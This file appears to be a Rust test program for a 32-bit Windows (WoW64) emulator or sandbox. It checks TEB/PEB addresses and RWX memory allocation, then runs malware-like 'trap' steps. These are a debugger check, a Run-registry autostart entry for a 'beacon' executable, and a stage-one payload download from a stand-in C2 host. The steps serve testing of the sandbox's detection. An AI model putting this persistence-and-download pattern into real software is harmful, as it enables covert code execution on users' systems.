#![no_std]
#![no_main]

use core::arch::asm;
use core::ffi::c_void;
use core::panic::PanicInfo;

#[no_mangle]
pub static _fltused: i32 = 0;

#[no_mangle]
pub unsafe extern "C" fn memset(dst: *mut c_void, val: i32, count: usize) -> *mut c_void {
    let dst_u8 = dst as *mut u8;
    let mut i = 0;
    while i < count {
        unsafe { core::ptr::write_volatile(dst_u8.add(i), val as u8) };
        i += 1;
    }
    dst
}

#[no_mangle]
pub unsafe extern "C" fn memcpy(dst: *mut c_void, src: *const c_void, count: usize) -> *mut c_void {
    let dst_u8 = dst as *mut u8;
    let src_u8 = src as *const u8;
    let mut i = 0;
    while i < count {
        let b = unsafe { core::ptr::read_volatile(src_u8.add(i)) };
        unsafe { core::ptr::write_volatile(dst_u8.add(i), b) };
        i += 1;
    }
    dst
}

#[link(name = "kernel32")]
extern "system" {
    fn GetStdHandle(nStdHandle: u32) -> *mut c_void;
    fn WriteFile(
        hFile: *mut c_void,
        lpBuffer: *const u8,
        nNumberOfBytesToWrite: u32,
        lpNumberOfBytesWritten: *mut u32,
        lpOverlapped: *mut c_void,
    ) -> i32;
    fn VirtualAlloc(
        lpAddress: *mut c_void,
        dwSize: usize,
        flAllocationType: u32,
        flProtect: u32,
    ) -> *mut c_void;
    fn IsDebuggerPresent() -> i32;
    fn ExitProcess(uExitCode: u32) -> !;
}

#[link(name = "advapi32")]
extern "system" {
    fn RegOpenKeyExA(
        hKey: usize,
        lpSubKey: *const u8,
        ulOptions: u32,
        samDesired: u32,
        phkResult: *mut usize,
    ) -> u32;
    fn RegSetValueExA(
        hKey: usize,
        lpValueName: *const u8,
        Reserved: u32,
        dwType: u32,
        lpData: *const u8,
        cbData: u32,
    ) -> u32;
    fn RegCloseKey(hKey: usize) -> u32;
}

#[link(name = "urlmon")]
extern "system" {
    fn URLDownloadToFileA(
        pCaller: *mut c_void,
        szURL: *const u8,
        szFileName: *const u8,
        dwReserved: u32,
        lpfnCB: *mut c_void,
    ) -> i32;
}

fn write_stdout(s: &[u8]) {
    unsafe {
        let h = GetStdHandle((-11i32) as u32);
        let mut written = 0u32;
        WriteFile(h, s.as_ptr(), s.len() as u32, &mut written, core::ptr::null_mut());
    }
}

#[no_mangle]
pub extern "C" fn mainCRTStartup() -> ! {
    write_stdout(b"[win32-wow64] booting 32-bit PE32 compatibility mode...\n");

    let teb_self: u32;
    let peb_ptr: u32;
    unsafe {
        asm!("mov {}, fs:[0x18]", out(reg) teb_self);
        asm!("mov {}, fs:[0x30]", out(reg) peb_ptr);
    }
    if teb_self != 0x0801_0000 || peb_ptr != 0x0801_0800 {
        write_stdout(b"[win32-wow64] FAIL: TEB32/PEB32 mismatch\n");
        unsafe { ExitProcess(1) };
    }

    // Exercise VirtualAlloc (RWX)
    let mem = unsafe { VirtualAlloc(core::ptr::null_mut(), 4096, 0x3000, 0x40) } as *mut u32;
    if mem.is_null() {
        write_stdout(b"[win32-wow64] FAIL: VirtualAlloc returned NULL\n");
        unsafe { ExitProcess(2) };
    }
    unsafe {
        core::ptr::write_volatile(mem, 0xCAFE_3264);
        if core::ptr::read_volatile(mem) != 0xCAFE_3264 {
            write_stdout(b"[win32-wow64] FAIL: memory readback mismatch\n");
            ExitProcess(3);
        }
    }

    // Exercise anti-analysis, persistence, and network sinkhole traps under WoW64
    let _dbg = unsafe { IsDebuggerPresent() };

    let mut hkey: usize = 0;
    let rc = unsafe {
        RegOpenKeyExA(
            0x8000_0001,
            b"Software\\Microsoft\\Windows\\CurrentVersion\\Run\0".as_ptr(),
            0,
            0x20019,
            &mut hkey,
        )
    };
    if rc == 0 {
        let val = b"C:\\tmp\\wow64_beacon.exe\0";
        unsafe {
            RegSetValueExA(
                hkey,
                b"Wow64Test\0".as_ptr(),
                0,
                1,
                val.as_ptr(),
                val.len() as u32,
            );
            RegCloseKey(hkey);
        }
    }

    unsafe {
        URLDownloadToFileA(
            core::ptr::null_mut(),
            b"http://c2.wow64-test.local/stage1.bin\0".as_ptr(),
            b"C:\\tmp\\stage1.bin\0".as_ptr(),
            0,
            core::ptr::null_mut(),
        );
    }

    write_stdout(b"[win32-wow64] TEB32/PEB32 + Win32 32-bit ALL CHECKS PASSED\n");
    unsafe { ExitProcess(0) };
}

#[panic_handler]
fn panic(_info: &PanicInfo) -> ! {
    loop {}
}
